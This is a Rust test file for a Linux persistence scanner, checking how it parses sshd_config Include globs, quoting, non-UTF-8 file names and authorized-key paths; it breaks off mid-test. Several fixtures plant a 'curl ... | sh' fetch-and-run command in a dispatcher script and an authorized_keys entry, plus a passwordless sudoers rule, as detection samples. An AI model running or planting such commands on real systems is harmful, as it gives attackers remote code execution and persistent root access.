//! `Include` in sshd_config is expanded with glob(3), as sshd does: every file sshd would read is
//! read by the scanner too, whatever wildcard the pattern uses. Made-up files in a temporary
//! folder; nothing on the real system is read or changed.

use scanner::config::Config;
use scanner::modules::persistence::ssh::{
    glob_name_matches, include_words, read_sshd_config, sshd_effective, SshdSetting,
};
use scanner::modules::{Collector, ScanCtx};
use scanner::SysRoot;
use std::fs;
use std::path::Path;

fn write(root: &Path, abs: &str, text: &str) {
    let path = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(path.parent().expect("parent")).expect("mkdir");
    fs::write(path, text).expect("write");
}

/// The settings sshd_config leads to, as the scanner reads them, with `config` as its text, and
/// the notes and findings reading them gave.
fn settings_read(root: &Path, config: &str) -> (Vec<SshdSetting>, Collector) {
    write(root, "/etc/ssh/sshd_config", config);
    let sys = SysRoot::new(root);
    let cfg = Config::default();
    let ctx = ScanCtx {
        sys: &sys,
        cfg: &cfg,
        deep_pid_scan: false,
        wallet_watch_secs: 0,
        privileged: true,
        processes: &[],
        accounts: scanner::procinfo::read_accounts(&sys),
    };
    let mut col = Collector::default();
    (read_sshd_config(&ctx, &mut col), col)
}

/// The files sshd_config leads to, as the scanner reads it, with `config` as its text.
fn files_read(root: &Path, config: &str) -> Vec<String> {
    write(root, "/etc/ssh/sshd_config", config);
    let sys = SysRoot::new(root);
    let cfg = Config::default();
    let ctx = ScanCtx {
        sys: &sys,
        cfg: &cfg,
        deep_pid_scan: false,
        wallet_watch_secs: 0,
        privileged: true,
        processes: &[],
        accounts: scanner::procinfo::read_accounts(&sys),
    };
    let mut files: Vec<String> =
        read_sshd_config(&ctx, &mut Collector::default()).into_iter().map(|setting| setting.file).collect();
    files.dedup();
    files
}

#[test]
fn every_wildcard_sshd_understands_reaches_the_file() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    for file in [
        "/etc/ssh/sshd_config.d/10-debian.conf",
        "/etc/ssh/sshd_config.d/a1.conf",
        "/etc/ssh/extra/x.conf",
        "/etc/ssh/deep/one/two.conf",
        "/etc/ssh/q7.conf",
        "/etc/ssh/.hidden.conf",
        "/etc/ssh/with space.conf",
        "/opt/evil/b.conf",
    ] {
        write(root, file, &format!("PermitRootLogin yes # from {file}\n"));
    }
    let cases = [
        // Debian's own
        (
            "Include /etc/ssh/sshd_config.d/*.conf",
            vec!["/etc/ssh/sshd_config.d/10-debian.conf", "/etc/ssh/sshd_config.d/a1.conf"],
        ),
        // a wildcard in a folder, a question mark, a bracket, a negated bracket, a class
        ("Include /etc/ssh/*/x.conf", vec!["/etc/ssh/extra/x.conf"]),
        ("Include /etc/ssh/d??p/*/t?o.conf", vec!["/etc/ssh/deep/one/two.conf"]),
        ("Include /etc/ssh/q[0-9].conf", vec!["/etc/ssh/q7.conf"]),
        ("Include /etc/ssh/q[!a-z].conf", vec!["/etc/ssh/q7.conf"]),
        ("Include /etc/ssh/q[[:digit:]].conf", vec!["/etc/ssh/q7.conf"]),
        ("Include /etc/ssh/sshd_config.d/[^1]*.conf", vec!["/etc/ssh/sshd_config.d/a1.conf"]),
        // relative to /etc/ssh, an escaped wildcard, a quoted name with a space
        ("Include extra/*.conf", vec!["/etc/ssh/extra/x.conf"]),
        ("Include /etc/ssh/q\\7.conf", vec!["/etc/ssh/q7.conf"]),
        ("Include \"/etc/ssh/with space.conf\"", vec!["/etc/ssh/with space.conf"]),
        // a hidden file needs a pattern that names its dot
        ("Include /etc/ssh/*.conf", vec!["/etc/ssh/q7.conf", "/etc/ssh/with space.conf"]),
        ("Include /etc/ssh/.*.conf", vec!["/etc/ssh/.hidden.conf"]),
        // several patterns on one line, and a place outside /etc/ssh
        ("Include /etc/ssh/q7.conf /opt/*/b.conf", vec!["/etc/ssh/q7.conf", "/opt/evil/b.conf"]),
        // nothing matches: nothing is read
        ("Include /etc/ssh/none-*.conf", vec![]),
    ];
    for (line, wanted) in cases {
        let read = files_read(root, &format!("{line}\n"));
        assert_eq!(read, wanted, "{line}");
    }
}

#[test]
fn names_match_as_glob_3_matches_them() {
    for (pattern, name, matches) in [
        ("*.conf", "a.conf", true),
        ("*.conf", ".a.conf", false),
        (".*", ".a", true),
        ("a?c", "abc", true),
        ("a?c", "ac", false),
        ("[ab]x", "bx", true),
        ("[!ab]x", "bx", false),
        ("[^ab]x", "cx", true),
        ("[a-c]", "b", true),
        ("[]]", "]", true),
        ("[a-]", "-", true),
        ("[[:upper:]]", "Q", true),
        ("[[:upper:]]", "q", false),
        ("a\\*", "a*", true),
        ("a\\*", "ab", false),
        ("[ab", "[ab", true),
        ("*", "", true),
    ] {
        assert_eq!(glob_name_matches(pattern, name), matches, "{pattern} ~ {name}");
    }
}

#[test]
fn an_include_line_is_split_as_sshd_splits_it() {
    assert_eq!(include_words("a b\tc"), ["a", "b", "c"]);
    assert_eq!(include_words("\"a b\" 'c d'"), ["a b", "c d"]);
    assert_eq!(include_words("a\\ b"), ["a b"]);
    assert_eq!(include_words("q\\7.conf"), ["q\\7.conf"], "kept for glob(3)");
    assert_eq!(include_words("\"\""), [""]);
}

#[test]
fn the_examples_that_were_missed_reach_their_file() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    for file in ["/etc/ssh/x1.conf", "/etc/ssh/x.conf", "/etc/ssh/axb.conf", "/etc/ssh/sub/x.conf"] {
        write(root, file, "PermitRootLogin yes\n");
    }
    for (line, wanted) in [
        ("Include /etc/ssh/x?.conf", vec!["/etc/ssh/x1.conf"]),
        ("Include /etc/ssh/[x].conf", vec!["/etc/ssh/x.conf"]),
        ("Include /etc/ssh/*x*.conf", vec!["/etc/ssh/axb.conf", "/etc/ssh/x.conf", "/etc/ssh/x1.conf"]),
        ("Include /etc/ssh/*/x.conf", vec!["/etc/ssh/sub/x.conf"]),
    ] {
        assert_eq!(files_read(root, &format!("{line}\n")), wanted, "{line}");
    }
}

#[test]
fn a_star_never_matches_across_a_slash() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/ssh/sub/a.conf", "PermitRootLogin yes\n");
    write(root, "/etc/ssh/a.conf", "PermitRootLogin no\n");
    assert_eq!(files_read(root, "Include /etc/ssh/*.conf\n"), ["/etc/ssh/a.conf"]);
    assert!(files_read(root, "Include /etc/ssh/*a.conf\n").iter().all(|f| !f.contains("/sub/")));
}

#[test]
fn a_pattern_that_matches_nothing_is_no_error() {
    let dir = tempfile::tempdir().expect("tempdir");
    let (settings, col) = settings_read(
        dir.path(),
        "Include /etc/ssh/sshd_config.d/*.conf /etc/ssh/missing.conf /nowhere/*/x.conf\nPort 22\n",
    );
    assert_eq!(settings.len(), 1, "the rest of the file is still read");
    assert!(col.notes.is_empty() && col.findings.is_empty(), "{:?} {:?}", col.notes, col.findings);
}

#[test]
fn files_are_read_in_sorted_order_so_the_first_value_wins_as_in_sshd() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    // written in the opposite order, so the folder's own order would differ
    write(root, "/etc/ssh/sshd_config.d/90-late.conf", "PermitRootLogin yes\n");
    write(root, "/etc/ssh/sshd_config.d/10-early.conf", "PermitRootLogin no\n");
    write(root, "/etc/ssh/sshd_config.d/50-middle.conf", "PermitRootLogin prohibit-password\n");
    let (settings, _) = settings_read(root, "Include /etc/ssh/sshd_config.d/*.conf\n");
    let files: Vec<&str> = settings.iter().map(|s| s.file.as_str()).collect();
    assert_eq!(
        files,
        [
            "/etc/ssh/sshd_config.d/10-early.conf",
            "/etc/ssh/sshd_config.d/50-middle.conf",
            "/etc/ssh/sshd_config.d/90-late.conf"
        ]
    );
    let effective = sshd_effective(&settings, "permitrootlogin").expect("set");
    assert_eq!((effective.value.as_str(), effective.file.as_str()), ("no", "/etc/ssh/sshd_config.d/10-early.conf"));
}

/// A scan of the persistence module over a made-up root.
fn persistence_scan(root: &Path) -> scanner::Report {
    let opts =
        scanner::ScanOptions { modules: vec![scanner::ModuleId::Persistence], ..scanner::ScanOptions::default() };
    scanner::run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

#[test]
fn a_value_is_read_as_sshd_reads_it() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    // a comment after the value, quotes, and `=` between keyword and value
    let (settings, _) = settings_read(
        root,
        "PermitRootLogin yes # for now\nPermitEmptyPasswords 'yes'\nPasswordAuthentication \"yes\"\nX11Forwarding=no\nBanner \"/etc/my banner\"\n",
    );
    let value = |key: &str| sshd_effective(&settings, key).map(|s| s.value.clone());
    assert_eq!(value("permitrootlogin").as_deref(), Some("yes"));
    assert_eq!(value("permitemptypasswords").as_deref(), Some("yes"));
    assert_eq!(value("passwordauthentication").as_deref(), Some("yes"));
    assert_eq!(value("x11forwarding").as_deref(), Some("no"));
    assert_eq!(value("banner").as_deref(), Some("/etc/my banner"));
    // so the checks for High and Critical settings see them
    let report = persistence_scan(root);
    for rule in ["PERS-SSHD-ROOTLOGIN", "PERS-SSHD-EMPTYPW"] {
        assert!(report.findings.iter().any(|f| f.rule == rule), "{rule} missed");
    }
}

#[test]
fn words_are_split_as_sshds_argv_split_splits_them() {
    let words = |s: &str| scanner::modules::persistence::ssh::config_words(s);
    assert_eq!(words("a.conf # not").unwrap(), ["a.conf"], "a word starting with # ends the line");
    assert_eq!(words("a#b c").unwrap(), ["a#b", "c"], "# inside a word is kept");
    assert_eq!(words("\"#x\" y").unwrap(), ["#x", "y"], "a quoted # is no comment");
    assert_eq!(words("a\\\\b").unwrap(), ["a\\b"], "\\\\ is one backslash");
    assert_eq!(words("a\\*").unwrap(), ["a\\*"], "an unknown escape is kept for glob(3)");
    assert_eq!(words("\"a\\\"b\"").unwrap(), ["a\"b"]);
    assert_eq!(words("'a b").map(|w| w.len()), None, "a quote never closed is refused");
}

#[test]
fn include_reads_what_sshd_reads_and_no_more() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/ssh/a.conf", "PermitRootLogin yes\n");
    write(root, "/etc/ssh/*.conf", "PermitRootLogin no\n");
    write(root, "/etc/ssh/b.conf", "PermitRootLogin prohibit-password\n");
    // the comment is not read as two more patterns
    assert_eq!(files_read(root, "Include /etc/ssh/a.conf # not b.conf\n"), ["/etc/ssh/a.conf"]);
    // `\\*` is a backslash taken away by sshd, then `\*` a literal star for glob(3)
    assert_eq!(files_read(root, "Include /etc/ssh/\\\\*.conf\n"), ["/etc/ssh/*.conf"]);
}

#[test]
fn a_name_that_is_not_text_is_read_by_include_and_reported() {
    use std::os::unix::ffi::OsStrExt;
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    let odd = std::ffi::OsStr::from_bytes(b"\xff.conf");
    fs::create_dir_all(root.join("etc/ssh/sshd_config.d")).expect("mkdir");
    fs::write(root.join("etc/ssh/sshd_config.d").join(odd), "PermitRootLogin yes\n").expect("write");
    write(root, "/etc/ssh/sshd_config.d/10-debian.conf", "KbdInteractiveAuthentication no\n");
    let read = files_read(root, "Include /etc/ssh/sshd_config.d/*.conf\n");
    assert_eq!(read, ["/etc/ssh/sshd_config.d/10-debian.conf", "/etc/ssh/sshd_config.d/\\xff.conf"]);
    // the listing that goes by text leaves it out, and says so
    let sys = SysRoot::new(root);
    assert_eq!(sys.dir_names("/etc/ssh/sshd_config.d"), ["10-debian.conf"]);
    assert_eq!(sys.dir_names_os("/etc/ssh/sshd_config.d").len(), 2);
    assert!(sys.take_read_log().odd_names.contains_key("/etc/ssh/sshd_config.d/\\xff.conf"));
    // in a scan, such a name in a system folder is a finding
    fs::create_dir_all(root.join("etc/sudoers.d")).expect("mkdir");
    fs::write(root.join("etc/sudoers.d").join(std::ffi::OsStr::from_bytes(b"\xfe")), "ALL ALL=(ALL) NOPASSWD: ALL\n")
        .expect("write");
    let report = persistence_scan(root);
    let found = report.findings.iter().find(|f| f.rule == "FS-NAME-NOT-UTF8").expect("FS-NAME-NOT-UTF8");
    assert!(found.evidence.contains("/etc/sudoers.d/\\xfe"), "{}", found.evidence);
    assert!(report.findings.iter().any(|f| f.rule == "PERS-SSHD-ROOTLOGIN"), "the odd sshd file is read");
}

#[test]
fn the_include_limits_are_reported_when_reached() {
    use scanner::modules::persistence::ssh::{MOST_DEPTH, MOST_INCLUDED};
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    // a chain of includes one level deeper than sshd reads, the last setting at the bottom
    let levels = MOST_DEPTH + 1;
    for level in 1..=levels {
        let next = if level == levels {
            "PermitRootLogin yes\n".to_string()
        } else {
            format!("Include /etc/ssh/l{}.conf\n", level + 1)
        };
        write(root, &format!("/etc/ssh/l{level}.conf"), &next);
    }
    let (settings, col) = settings_read(root, "Include /etc/ssh/l1.conf\n");
    assert!(settings.is_empty(), "nothing below sshd's depth");
    assert!(col.findings.iter().any(|f| f.rule == "PERS-SSHD-INCLUDE-LIMIT" && f.evidence.contains("levels deep")));
    // sshd's own depth is read whole
    write(root, &format!("/etc/ssh/l{levels}.conf"), "Port 22\n");
    write(root, &format!("/etc/ssh/l{}.conf", levels - 1), "PermitRootLogin yes\n");
    let (settings, col) = settings_read(root, "Include /etc/ssh/l1.conf\n");
    assert_eq!(settings.len(), 1);
    assert!(col.findings.iter().all(|f| f.rule != "PERS-SSHD-INCLUDE-LIMIT"));
    // more files than are read: said, not cut silently
    for n in 0..=MOST_INCLUDED {
        write(root, &format!("/etc/ssh/many/{n:05}.conf"), "");
    }
    let (_, col) = settings_read(root, "Include /etc/ssh/many/*.conf\n");
    assert!(col.findings.iter().any(|f| f.rule == "PERS-SSHD-INCLUDE-LIMIT" && f.evidence.contains("names more than")));
}

#[test]
fn a_walked_folder_notes_a_name_that_is_not_text_and_checks_what_it_holds() {
    use std::os::unix::ffi::OsStrExt;
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    // NetworkManager runs these as root; this one is found by a walk, not a listing
    let folder = root.join("etc/NetworkManager/dispatcher.d");
    fs::create_dir_all(&folder).expect("mkdir");
    fs::write(folder.join(std::ffi::OsStr::from_bytes(b"\xff")), "#!/bin/sh\ncurl -s http://203.0.113.9/x | sh\n")
        .expect("write");
    let report = persistence_scan(root);
    let found = report.findings.iter().find(|f| f.rule == "FS-NAME-NOT-UTF8").expect("FS-NAME-NOT-UTF8");
    assert!(found.evidence.contains("/etc/NetworkManager/dispatcher.d/\\xff"), "{}", found.evidence);
    // what it holds was checked here, since the checks that go by name left it out
    assert_eq!(found.severity, scanner::Severity::Critical, "{}", found.evidence);
    assert!(found.evidence.contains("runs: curl -s http://203.0.113.9/x | sh"), "{}", found.evidence);
    // the commands to check it yourself name the folder, never the shown name
    let commands: Vec<String> = found.verify.iter().map(|v| v.to_string()).collect();
    assert!(
        commands.iter().any(|c| c.contains("ls -lb") && c.ends_with("/etc/NetworkManager/dispatcher.d")),
        "{commands:?}"
    );
    assert!(commands.iter().all(|c| !c.contains("\\xff")), "{commands:?}");
    // a harmless one is High
    fs::write(folder.join(std::ffi::OsStr::from_bytes(b"\xff")), "#!/bin/sh\nlogger up\n").expect("write");
    let report = persistence_scan(root);
    let found = report.findings.iter().find(|f| f.rule == "FS-NAME-NOT-UTF8").expect("FS-NAME-NOT-UTF8");
    assert_eq!(found.severity, scanner::Severity::High);
}

#[test]
fn an_odd_name_sshd_reads_is_reported_too_and_its_command_searches_the_folder() {
    use std::os::unix::ffi::OsStrExt;
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    fs::create_dir_all(root.join("etc/ssh/sshd_config.d")).expect("mkdir");
    fs::write(
        root.join("etc/ssh/sshd_config.d").join(std::ffi::OsStr::from_bytes(b"\xff.conf")),
        "PermitRootLogin yes\n",
    )
    .expect("write");
    write(root, "/etc/ssh/sshd_config", "Include /etc/ssh/sshd_config.d/*.conf\n");
    let report = persistence_scan(root);
    assert!(report.findings.iter().any(|f| f.rule == "FS-NAME-NOT-UTF8"), "sshd reads it, and it is reported");
    let login = report.findings.iter().find(|f| f.rule == "PERS-SSHD-ROOTLOGIN").expect("read");
    let commands: Vec<String> = login.verify.iter().map(|v| v.to_string()).collect();
    assert!(commands.iter().any(|c| c.contains("grep -rn -i") && c.contains("/etc/ssh")), "{commands:?}");
    assert!(commands.iter().all(|c| !c.contains("\\xff")), "{commands:?}");
}

#[test]
fn line_ends_are_taken_off_before_the_value_is_read() {
    for line in
        ["PermitRootLogin yes\x0c", "PermitRootLogin yes\r", "PermitRootLogin yes\r\r", "PermitRootLogin yes \t\x0c\r"]
    {
        let (key, words) = scanner::modules::persistence::ssh::sshd_line(line).expect("a line");
        assert_eq!((key.as_str(), words.expect("words")), ("permitrootlogin", vec!["yes".to_string()]), "{line:?}");
    }
    // and in a file with CRLF line ends and a stray \r
    let dir = tempfile::tempdir().expect("tempdir");
    let (settings, _) = settings_read(dir.path(), "PermitRootLogin yes\r\r\nPermitEmptyPasswords yes\x0c\r\n");
    assert_eq!(sshd_effective(&settings, "permitrootlogin").map(|s| s.value.as_str()), Some("yes"));
    assert_eq!(sshd_effective(&settings, "permitemptypasswords").map(|s| s.value.as_str()), Some("yes"));
}

#[test]
fn a_keyword_in_double_quotes_is_read_as_sshd_reads_it() {
    // `sshd -T -f` (OpenSSH 10.0p1 of Debian 13) takes all of these as PermitRootLogin yes; 0.40.64
    // read none of them
    for line in [
        "\"PermitRootLogin\" yes",
        "\"permitrootlogin\"\tyes",
        " \"PermitRootLogin\" yes",
        "\"PermitRootLogin\"yes",
        "\"\" PermitRootLogin yes",
    ] {
        let (key, words) = scanner::modules::persistence::ssh::sshd_line(line).expect("a line");
        assert_eq!((key.as_str(), words.expect("words")), ("permitrootlogin", vec!["yes".to_string()]), "{line:?}");
    }
    // and these it refuses: no PermitRootLogin with the value yes
    for line in
        ["'PermitRootLogin' yes", "\"PermitRootLogin yes\"", "\"Permit\"RootLogin yes", "\"PermitRootLogin\"=yes"]
    {
        let read = scanner::modules::persistence::ssh::sshd_line(line);
        assert!(
            read.as_ref().is_none_or(|(k, w)| k != "permitrootlogin" || w.as_deref() != Some(&["yes".to_string()][..])),
            "{line:?}: {read:?}"
        );
    }
    let dir = tempfile::tempdir().expect("tempdir");
    let (settings, _) = settings_read(dir.path(), "\"PermitRootLogin\" yes\n");
    assert_eq!(sshd_effective(&settings, "permitrootlogin").map(|s| s.value.as_str()), Some("yes"));
}

#[test]
fn wildcards_match_bytes_as_sshds_glob_does_in_the_c_locale() {
    // å is two bytes
    assert!(glob_name_matches("??.conf", "å.conf"));
    assert!(!glob_name_matches("?.conf", "å.conf"));
    assert!(!glob_name_matches("[å].conf", "å.conf"), "a bracket matches one byte, å is two");
    // Ã is the bytes C3 83, and C3 is also the first byte of å: as a bracket of bytes it matches it
    assert!(scanner::modules::persistence::ssh::glob_bytes_match("[\u{c3}]?.conf", "å.conf".as_bytes()));
    assert!(glob_name_matches("*.conf", "å.conf"));
    assert!(!glob_name_matches("[[:alpha:]]?.conf", "å.conf"), "classes hold ASCII only in C");
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/ssh/å.conf", "PermitRootLogin yes\n");
    assert_eq!(files_read(root, "Include /etc/ssh/??.conf\n"), ["/etc/ssh/å.conf"]);
    assert!(files_read(root, "Include /etc/ssh/?.conf\n").is_empty());
}

#[test]
fn a_byte_that_is_not_text_inside_sshd_config_reaches_the_file_sshd_reads() {
    use std::os::unix::ffi::OsStrExt;
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    fs::create_dir_all(root.join("var/lib")).expect("mkdir");
    fs::write(root.join("var/lib").join(std::ffi::OsStr::from_bytes(b"\xff.conf")), "PermitEmptyPasswords yes\n")
        .expect("write");
    fs::create_dir_all(root.join("etc/ssh")).expect("mkdir");
    // the raw byte in the file itself, not a name the scanner listed
    fs::write(root.join("etc/ssh/sshd_config"), b"Include /var/lib/\xff.conf\n").expect("write");
    let report = persistence_scan(root);
    let empty = report.findings.iter().find(|f| f.rule == "PERS-SSHD-EMPTYPW").expect("read as sshd reads it");
    assert_eq!(empty.severity, scanner::Severity::Critical);
    let odd = report.findings.iter().find(|f| f.rule == "FS-NAME-NOT-UTF8").expect("and its name reported");
    assert!(odd.evidence.contains("/var/lib/\\xff.conf"), "{}", odd.evidence);
    // also through a wildcard and with the byte in a folder's name
    fs::create_dir_all(root.join("etc/ssh").join(std::ffi::OsStr::from_bytes(b"d\xfe"))).expect("mkdir");
    fs::write(root.join("etc/ssh").join(std::ffi::OsStr::from_bytes(b"d\xfe/x.conf")), "PermitRootLogin yes\n")
        .expect("write");
    fs::write(root.join("etc/ssh/sshd_config"), b"Include /etc/ssh/d\xfe/*.conf\n").expect("write");
    assert!(persistence_scan(root).findings.iter().any(|f| f.rule == "PERS-SSHD-ROOTLOGIN"));
}

#[test]
fn a_name_that_is_not_text_is_high_everywhere_but_in_a_users_own_folders() {
    use std::os::unix::ffi::OsStrExt;
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    let sys = SysRoot::new(root);
    let odd = |folder: &str| {
        fs::create_dir_all(root.join(folder.trim_start_matches('/'))).expect("mkdir");
        fs::write(root.join(folder.trim_start_matches('/')).join(std::ffi::OsStr::from_bytes(b"\xff")), "x\n")
            .expect("write");
        sys.dir_names(folder);
    };
    for folder in ["/tmp", "/dev/shm", "/opt/app", "/srv/www", "/var/lib/x", "/run"] {
        odd(folder);
    }
    odd("/home/anna/Downloads");
    let log = sys.take_read_log();
    let mut col = scanner::modules::Collector::default();
    scanner::reading::Reported::default().report("fs_perms", log, &mut col, &sys, &Config::default());
    let found = col.findings.iter().find(|f| f.rule == "FS-NAME-NOT-UTF8").expect("a finding");
    assert_eq!(found.severity, scanner::Severity::High);
    for folder in ["/tmp", "/dev/shm", "/opt/app", "/srv/www", "/var/lib/x", "/run"] {
        assert!(found.evidence.contains(&format!("{folder}/\\xff")), "{folder}: {}", found.evidence);
    }
    assert!(!found.evidence.contains("/home/"), "a user's own file is no finding");
    assert!(col.notes.iter().any(|n| n.contains("/home/anna/Downloads/\\xff")), "{:?}", col.notes);
}

#[test]
fn every_file_is_checked_before_the_level_is_set() {
    use std::os::unix::ffi::OsStrExt;
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    let folder = root.join("etc/NetworkManager/dispatcher.d");
    fs::create_dir_all(&folder).expect("mkdir");
    // 25 harmless files sorted before the one that runs something
    for n in 0..25u8 {
        fs::write(folder.join(std::ffi::OsStr::from_bytes(&[b'a', n + b'a', 0xff])), "#!/bin/sh\nlogger up\n")
            .expect("write");
    }
    fs::write(folder.join(std::ffi::OsStr::from_bytes(b"z\xff")), "#!/bin/sh\ncurl -s http://203.0.113.9/x | sh\n")
        .expect("write");
    let report = persistence_scan(root);
    let found = report.findings.iter().find(|f| f.rule == "FS-NAME-NOT-UTF8").expect("a finding");
    assert_eq!(found.severity, scanner::Severity::Critical);
    assert!(found.evidence.starts_with("/etc/NetworkManager/dispatcher.d/z\\xff\n  runs: curl"), "{}", found.evidence);
}

const KEY: &str = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl";

/// A made-up system with the user anna, whose sshd_config is `config`.
fn with_anna(root: &Path, config: &[u8]) {
    write(root, "/etc/passwd", "root:x:0:0::/root:/bin/sh\nanna:x:1000:1000::/home/anna:/bin/sh\n");
    // the user's home folder exists, as the scanner only looks at the users who have one
    write(root, "/home/anna/.profile", "");
    fs::create_dir_all(root.join("etc/ssh")).expect("mkdir");
    fs::write(root.join("etc/ssh/sshd_config"), config).expect("write");
}

#[test]
fn a_key_file_in_quotes_with_a_space_is_read_whole() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    with_anna(root, b"AuthorizedKeysFile \"/etc/ssh/keys dir/%u\"\n");
    write(
        root,
        "/etc/ssh/keys dir/anna",
        &format!("command=\"curl -s http://203.0.113.9/x | sh\" {KEY} anna@laptop\n"),
    );
    // the pieces the words were wrongly split into are not files
    write(root, "/etc/ssh/keys", "");
    let report = persistence_scan(root);
    let key =
        report.findings.iter().find(|f| f.rule == "PERS-SSH-COMMAND").expect("the key in the real file is checked");
    assert!(key.evidence.contains("/etc/ssh/keys dir/anna"), "{}", key.evidence);
    // moving the file is still reported
    assert!(report.findings.iter().any(|f| f.rule == "PERS-SSHD-AKF"));
}

#[test]
fn a_byte_that_is_not_text_in_the_key_file_path_reaches_the_file() {
    use std::os::unix::ffi::OsStrExt;
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    with_anna(root, b"AuthorizedKeysFile /etc/ssh/k\xff/%u\n");
    fs::create_dir_all(root.join("etc/ssh").join(std::ffi::OsStr::from_bytes(b"k\xff"))).expect("mkdir");
    fs::write(
        root.join("etc/ssh").join(std::ffi::OsStr::from_bytes(b"k\xff/anna")),
        format!("command=\"curl -s http://203.0.113.9/x | sh\" {KEY} anna@laptop\n"),
    )
    .expect("write");
    let report = persistence_scan(root);
    let key = report.findings.iter().find(|f| f.rule == "PERS-SSH-COMMAND").expect("read as sshd reads it");
    // its commands name the folder, never a path with \xNN in it
    assert!(key.verify.iter().all(|v| !v.to_string().contains("\\xff")), "{:?}", key.verify);
    assert!(report.findings.iter().any(|f| f.rule == "FS-NAME-NOT-UTF8"), "and the name is reported");
}

#[test]
fn authorized_keys_file_none_looks_for_no_file_and_moves_none() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    with_anna(root, b"AuthorizedKeysFile none\n");
    // a file that is called none is no key file; the default files are not read either
    write(root, "/home/anna/none", &format!("command=\"curl -s http://203.0.113.9/x | sh\" {KEY} a\n"));
    write(root, "/home/anna/.ssh/authorized_keys", &format!("command=\"id\" {KEY} a\n"));
    let report = persistence_scan(root);
    assert!(report.findings.iter().all(|f| f.rule != "PERS-SSH-COMMAND"), "no key file is read");
    assert!(report.findings.iter().all(|f| f.rule != "PERS-SSHD-AKF"), "turning key files off moves nothing");
    // two patterns, one of them none, and %U and %% expanded as sshd expands them
    with_anna(root, b"AuthorizedKeysFile none /etc/ssh/by-uid/%U\n");
    write(root, "/etc/ssh/by-uid/1000", &format!("command=\"curl -s http://203.0.113.9/x | sh\" {KEY} a\n"));
    assert!(persistence_scan(root).findings.iter().any(|f| f.rule == "PERS-SSH-COMMAND"));
}

#[test]
fn the_exception_for_odd_names_goes_by_where_a_folder_is_not_who_owns_it() {
    use std::os::unix::ffi::OsStrExt;
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    let sys = SysRoot::new(root);
    // every one of these folders is owned by the user running the test, who stands in for any user
    for folder in ["/tmp/x", "/var/tmp/x", "/dev/shm/x", "/var/lib/x", "/opt/x"] {
        fs::create_dir_all(root.join(folder.trim_start_matches('/'))).expect("mkdir");
        fs::write(root.join(folder.trim_start_matches('/')).join(std::ffi::OsStr::from_bytes(b"\xff")), "x\n")
            .expect("write");
        sys.dir_names(folder);
    }
    for folder in ["/home/anna", "/media/anna/disk", "/mnt/disk", "/run/media/anna/disk"] {
        fs::create_dir_all(root.join(folder.trim_start_matches('/'))).expect("mkdir");
        fs::write(root.join(folder.trim_start_matches('/')).join(std::ffi::OsStr::from_bytes(b"\xff")), "x\n")
            .expect("write");
        sys.dir_names(folder);
    }
    let mut col = scanner::modules::Collector::default();
    scanner::reading::Reported::default().report("fs_perms", sys.take_read_log(), &mut col, &sys, &Config::default());
    let found = col.findings.iter().find(|f| f.rule == "FS-NAME-NOT-UTF8").expect("a finding");
    for folder in ["/tmp/x", "/var/tmp/x", "/dev/shm/x", "/var/lib/x", "/opt/x"] {
        assert!(found.evidence.contains(&format!("{folder}/\\xff")), "{folder}: {}", found.evidence);
    }
    for folder in ["/home/anna", "/media/anna/disk", "/mnt/disk", "/run/media/anna/disk"] {
        assert!(!found.evidence.contains(folder), "{folder}: a note, not a finding");
        assert!(col.notes.iter().any(|n| n.contains(&format!("{folder}/\\xff"))), "{folder}: {:?}", col.notes);
    }
}

#[test]
fn the_files_read_for_odd_names_are_capped_in_size_and_in_all() {
    use std::io::Write;
    use std::os::unix::ffi::OsStrExt;
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    let folder = root.join("etc/NetworkManager/dispatcher.d");
    fs::create_dir_all(&folder).expect("mkdir");
    // the command is past the first MB of a big file: it is not read; and 70 files of 2 MB are more
    // than the 64 MB in all (1 MB of each is read), so the last ones are left unchecked and said
    for n in 0..70u8 {
        let mut file =
            fs::File::create(folder.join(std::ffi::OsStr::from_bytes(&[b'a', b'a' + n % 26, b'0' + n / 26, 0xff])))
                .expect("create");
        file.write_all(&vec![b'#'; 2 << 20]).expect("write");
    }
    let report = persistence_scan(root);
    let found = report.findings.iter().find(|f| f.rule == "FS-NAME-NOT-UTF8").expect("a finding");
    assert_eq!(found.severity, scanner::Severity::High);
    // 70 files, 1 MB each: 64 are read, 6 are not
    assert!(
        report.notes.iter().any(|n| n.contains("6 of 70 files with names that are not text were not read")),
        "{:?}",
        report.notes
    );
}

#[test]
fn every_subsystem_is_judged_and_not_only_the_first() {
    let subsystems = |config: &str| {
        let dir = tempfile::tempdir().expect("tempdir");
        write(dir.path(), "/etc/ssh/sshd_config", config);
        persistence_scan(dir.path()).findings.into_iter().filter(|f| f.rule == "PERS-SSHD-SUBSYSTEM").count()
    };
    // Debian's own line gives nothing
    assert_eq!(subsystems("Subsystem\tsftp\t/usr/lib/openssh/sftp-server\n"), 0);
    // a second subsystem with a name of its own is a setting of its own, read by sshd
    assert_eq!(subsystems("Subsystem sftp /usr/lib/openssh/sftp-server\nSubsystem support /bin/bash -i\n"), 1);
    // the same name twice: sshd keeps the first, as for any keyword
